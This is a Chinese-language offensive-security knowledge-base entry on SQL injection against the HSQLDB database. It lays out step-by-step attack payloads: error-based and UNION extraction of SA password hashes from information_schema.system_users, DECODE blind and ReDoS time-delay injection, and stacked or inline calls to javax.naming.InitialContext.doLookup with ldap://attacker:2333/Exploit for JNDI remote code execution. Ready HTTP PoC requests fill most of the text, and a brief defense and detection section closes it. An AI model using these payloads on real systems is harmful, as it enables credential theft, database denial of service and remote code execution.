---
id: web-generic-sqli-hsqldb-error-union-decode-time-stacked
title: HSQLDB SQL 注入实战：LOAD_FILE 路径带出与 REGEXP_REPLACE 非法 flags 报错注入、system_users UNION、DECODE 布尔盲注、REGEXP_MATCHES ReDoS 延时与默认堆叠调用 Java 方法
type: scenario
domain: web
path: web/generic/sqli
technique: hsqldb-sqli-error-union-boolean-time-stacked
tags:
- sqli
- hsqldb
- java
- error-based
- union
- boolean-blind
- time-blind
- stacked-queries
- jndi
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-18'
updated: '2026-11-18'
verification:
  verified_by: verifier-V946
  verified_at: '2026-11-18T03:09:43+08:00'
  notes: '已对照原文与图24-39等核对：sql.restrict_exec 默认 false(图24)、LOAD_FILE 路径报错 Access is denied: x:/SA~e10adc...(图25/26/31)、REGEXP_REPLACE 第6参数(data[5])→regexpParams default X_22511(图27/29/30)、Error.error 正则搜点(图28)、order by 13 正常/14 invalid ORDER BY(图32/33)、UNION 取 system_users SA~MD5(图34)、DECODE 布尔盲注脚本(图35)、REGEXP_MATCHES 3679.9ms 延时(图36)、延时盲注脚本(图37)、堆叠 CALL InitialContext.doLookup 报 incompatible data type 但计算器已弹出(图38)、非堆叠表达式调用(图39)均一致。原文仅称演示版本 2.5.1，未给受影响区间，不设 affected_versions。REGEXP_MATCHES ReDoS 仅作延时盲注信道、非 DoS 目标卡，卡内已注明 CPU 风险。dedup：仅与 HSQLDB CALL 静态方法卡 related（CALL 机制 vs 注入技巧/堆叠入口），非同链。'
url: /docs/web/generic/sqli/web-generic-sqli-hsqldb-error-union-decode-time-stacked/
draft: false
kb_aliases:
- HSQLDB 注入
- HSQLDB 报错注入
- LOAD_FILE 报错注入
- REGEXP_REPLACE 报错注入
- information_schema.system_users
- HSQLDB 堆叠注入
- REGEXP_MATCHES 延时
- DECODE 盲注
---

## 一句话结论

HSQLDB 的 SQL 注入与主流数据库类似（报错、UNION、布尔盲注），但方言细节不同：报错注入可用 `LOAD_FILE` 把参数（内层查询结果）当路径读取，失败时异常信息回显路径内容，或用 `REGEXP_REPLACE` 的第 6 个 flags 参数触发 `invalid function argument` 回显参数；UNION 可从 `information_schema.system_users` 直接读出 `user_name~password_digest`（SA 的 MD5）；布尔盲注用 `DECODE(expr,值,1,0)` 当 IF、`SUBSTR/LENGTH/HEX` 逐位取数；没有原生 sleep，可用 `REGEXP_MATCHES('aaa...X','(a+)+')` 的 ReDoS 造成约 4 秒延时（有 CPU 过载风险）；且 `sql.restrict_exec` 默认 false，`Statement.execute()` 默认允许堆叠多条语句，可直接堆叠 `CALL "javax.naming.InitialContext.doLookup"('ldap://...')` 调 Java 方法 RCE；不能堆叠时也可把方法调用直接接在查询表达式里触发。

## 原理

- **HSQLDB 语法面**：HSQLDB 2.x 支持现代 SQL 标准（`information_schema`、`concat`、`top 1`、`SUBSTR/HEX/DECODE`），常见注入原语基本齐备；`USER()`、`DATABASE()` 等函数可用。
- **堆叠默认开启**：HSQLDB 的 `sql.restrict_exec` 属性默认 `false`，文档说明此时 `Statement.execute()` 等方法可执行多条以分号拼接的语句（历史兼容原因，默认拒绝会破坏大量存量应用）。因此 SQL 注入一旦到达 `execute`/`executeQuery`，就可以堆叠任意 SQL（包括 `CALL` 与 `SCRIPT`）。
- **报错注入一：LOAD_FILE**：`LOAD_FILE` 的实现把第一个参数当文件路径读取（内部经 `SessionData.getFile` 校验 `getSecurePath(name, allowFull=false, includeRes=false)`，相对路径限制在数据库目录）；读取/校验失败时抛出的错误信息会带上完整路径参数。把内层查询结果 concat 进路径，就被原样回显：`load_file(concat('x:/',(SELECT top 1 concat(user_name,'~',password_digest) FROM information_schema.system_users)))` 触发 `Access is denied: x:/SA~e10adc...`。即使文件不存在，异常 message 同样含路径。
- **报错注入二：REGEXP_REPLACE 的 flags 参数**：`REGEXP_REPLACE(source, pattern, replace, flags...)` 的第 6 个参数（data[5]）交给 `FunctionCustom.regexpParams()` 解析，只接受 `i/c/n/m` 四种字符，switch 的 `default` 分支执行 `throw Error.error(ErrorCode.X_22511, params)`——params 原样进入 `invalid function argument: ~SA` 异常。函数参数不限于字面量，`concat('~',user())` 即可回显。
- **系统性找报错点的方法**：在 HSQLDB 源码中搜索 `Error.error\(.*, .*\)`，逐个向上追到可从 SQL 调用的函数，凡是把用户参数放进错误 message 的都可作为报错注入点。
- **UNION**：先用 `order by` 递增确定列数（`order by 13` 正常、`14` 抛 `invalid ORDER BY expression`），再 `and 1=2 union select database(),(SELECT top 1 concat(user_name,'~',password_digest) FROM information_schema.system_users),null,...` 把账号口令哈希注入到可回显列（HSQLDB 的 `system_users` 保存 user_name 与 password_digest，可一次拿全）。
- **布尔盲注**：`DECODE(expr, 比较值, 1, 0)` 相当于 MySQL 的 `IF`；配合 `SUBSTR(HEX(USER()), pos, 1)` 逐位比较，页面正常/异常（或内容差异）作为布尔信道。
- **延时盲注**：HSQLDB 没有 `SLEEP`。`REGEXP_MATCHES('aaaa...aX','(a+)+')` 触发正则回溯爆炸（ReDoS），实测约 3.7-4 秒，a 越多越慢；把该调用放进 `DECODE` 的真分支即可构造延时布尔盲注。注意这是 CPU 资源消耗型延时，参数过大可能卡死数据库，测试时控制长度（一般 5 秒以内即可）。
- **堆叠到 RCE**：堆叠 `CALL "javax.naming.InitialContext.doLookup"('ldap://attacker:2333/Exploit')`（或 `java.rmi.Naming.list`）即触发 JNDI 远程类加载/反序列化（JDK 高版本受 trustURLCodebase 限制，可用本地工厂类绕过）；即使页面报 `incompatible data type in conversion: from SQL type OTHER to java.lang.String`，方法调用已在服务端执行。不能堆叠时可直接把方法调用写成表达式：`and "javax.naming.InitialContext.doLookup"('ldap://...')!=null and 'a'='a`。

## 触发条件

- 用户输入被拼接进 HSQLDB 查询（Java 应用使用 HSQLDB 嵌入式/HTTP 服务，或 hsqldb 后端）。
- 应用把 SQL 交给 `Statement.executeQuery/execute`（默认允许多语句；若 `sql.restrict_exec=true` 则堆叠被拒，但报错/UNION/盲注仍可用）。
- 报错需应用把数据库异常信息回显到页面/响应；盲注只需页面行为可区分。
- RCE/文件写需要数据库进程有相应权限与 classpath 依赖（JNDI 侧需可外连 ldap/rmi，或本地工厂类）。

## 利用步骤

1. **判型**：`'` 触发 `SQLSyntaxErrorException`，报错栈含 `org.hsqldb.jdbc.JDBCUtil.sqlException`；`and 1=1`/`1=2` 差异确认注入。
2. **列数**：`order by N` 递增，找到报错前最后一列。
3. **报错回显**：`and load_file(concat('x:/',(SELECT top 1 concat(user_name,'~',password_digest) FROM information_schema.system_users)))!=null and '1'='1`，或 `and REGEXP_REPLACE('','','','',1,concat('~',user()))='1`，从 500 页面读异常 message。
4. **UNION 取数**：`and 1=2 union select database(),(SELECT top 1 concat(user_name,'~',password_digest) FROM information_schema.system_users),null,...--!`，回显列中读出 `SA~<MD5>`。
5. **盲注（无回显时）**：布尔用 `and decode(substr(hex(user()),1,1),'5',1,0)=1--!`；延时用 `and decode(substr(hex(user()),1,1),'5',REGEXP_MATCHES('aaaaaaaaaaaaaaaaaaaaaaaaaaaX',concat('(a',CHAR(43),')',CHAR(43))),0)=1--!`（CHAR(43) 拼 `+` 规避过滤），按响应耗时判断。
6. **堆叠 RCE**：`test';CALL "javax.naming.InitialContext.doLookup"('ldap://attacker:2333/Exploit');--!`；不能堆叠时用 `and "javax.naming.InitialContext.doLookup"('ldap://...')!=null and 'a'='a`。
7. **哈希破解**：`system_users.password_digest` 为无盐 MD5，直接撞库/在线查询还原明文。

## PoC

```http
# 报错注入（LOAD_FILE 路径带出账号哈希）
GET /query?keyword=test' and load_file(concat('x:/',(SELECT top 1 concat(user_name,'~',password_digest) FROM information_schema.system_users)))!=null and '1'='1 HTTP/1.1

# 报错注入（REGEXP_REPLACE 非法 flags）
GET /query?keyword=test' and REGEXP_REPLACE('','','','',1,concat('~',user()))='1 HTTP/1.1

# UNION
GET /query?keyword=test' and 1=2 union select database(),(SELECT top 1 concat(user_name,'~',password_digest) FROM information_schema.system_users),null,null,null,null,null,null,null,null,null,true,null from INFORMATION_SCHEMA.TABLES--! HTTP/1.1

# 堆叠调用 JNDI
GET /query?keyword=test';CALL "javax.naming.InitialContext.doLookup"('ldap://127.0.0.1:2333/Exploit');--! HTTP/1.1

# 非堆叠方法调用
GET /query?keyword=test' and "javax.naming.InitialContext.doLookup"('ldap://127.0.0.1:2333/Exploit')!=null and 'a'='a HTTP/1.1
```

响应特征（实测）：

```text
HTTP Status 500 - java.sql.SQLException: Access is denied: x:/SA~e10adc3949ba59abbe56e057f20f883e
HTTP Status 500 - java.sql.SQLDataException: invalid function argument: ~SA
{"TABLE_CAT":"data","TABLE_SCHEM":"SA~e10adc3949ba59abbe56e057f20f883e","READ_ONLY":"TRUE"}
```

说明：HSQLDB 无独立 SLEEP，延时信道用 `REGEXP_MATCHES('aaaaaaaaaaaaaaaaaaaaaaaaaaaX','(a+)+')`（实测 3679.9ms）；该调用消耗 CPU，长度需控制。PoC 未在本机复跑。

## 变体与关联

- **变体（延时替代）**：查大表/笛卡尔积造成耗时；任何可被 SQL 触发的耗时函数都可作为延时信道。
- **变体（报错点挖掘）**：源码 `Error.error\(.*, .*\)` 正则批量定位；除 LOAD_FILE/REGEXP_REPLACE 外，其他把参数拼进异常 message 的内置函数同样可用。
- **关联**：[[web-java-component-hsqldb-load-file-import-script-webshell]]（同一 SQL 执行前提下的文件读写与 SCRIPT 写 webshell）、[[web-java-component-hsqldb-call-static-method-rce]]（CALL 静态方法调用体系）、[[web-generic-sqli-oracle-utl-http-httpuritype-oob]]（其他数据库的无回显 OOB 报错手法）。
- **边界**：`sql.restrict_exec=true` 时堆叠不可用；应用不使用 `executeQuery/execute` 直接拼 SQL、启用参数化查询时注入不成立；报错页不展示异常时改用盲注。

## 检测与防御

- **防御**：参数化查询（PreparedStatement）杜绝拼接；设置 `sql.restrict_exec=true` 关闭多语句；最小权限运行数据库进程；移除/限制 `information_schema` 访问。
- **检测**：SQL 日志中出现 `load_file(`、`REGEXP_REPLACE(` 带 `~` 等异常参数、`information_schema.system_users`、`REGEXP_MATCHES('aaaa` 长串、`CALL "javax.naming`、分号后接 `CALL`/`SCRIPT` 等堆叠特征；HTTP 500 页面回显 `Access is denied: <路径>`/`invalid function argument:` 即注入成功信号。
